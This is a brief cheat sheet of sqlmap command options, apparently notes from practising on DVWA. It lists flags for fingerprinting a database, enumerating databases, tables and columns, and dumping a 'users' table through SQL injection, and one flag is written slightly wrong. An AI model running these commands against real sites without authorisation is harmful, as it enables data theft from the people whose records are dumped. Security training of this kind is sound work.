`sqlmap -hh` - help

`-u "192.168.21.22/phppage"` - url command, url has to be in quotes

`-b` - get dbms banner

`-f` - fingerprint

`-dbs` - enumerate databases

`-u "http://www.site.com/section.php?id=51" --tables -D dvwa` - syntax for enumerating tables of a db (in this case dvwa)

'`-u "http://www.site.com/section.php?id=51" --columns -D dvwa -T users` - syntax for enumerating columns of table of db

`-u "http://www.site.com/section.php?id=51" --dump -D dvwa -T users` - dump contents of table 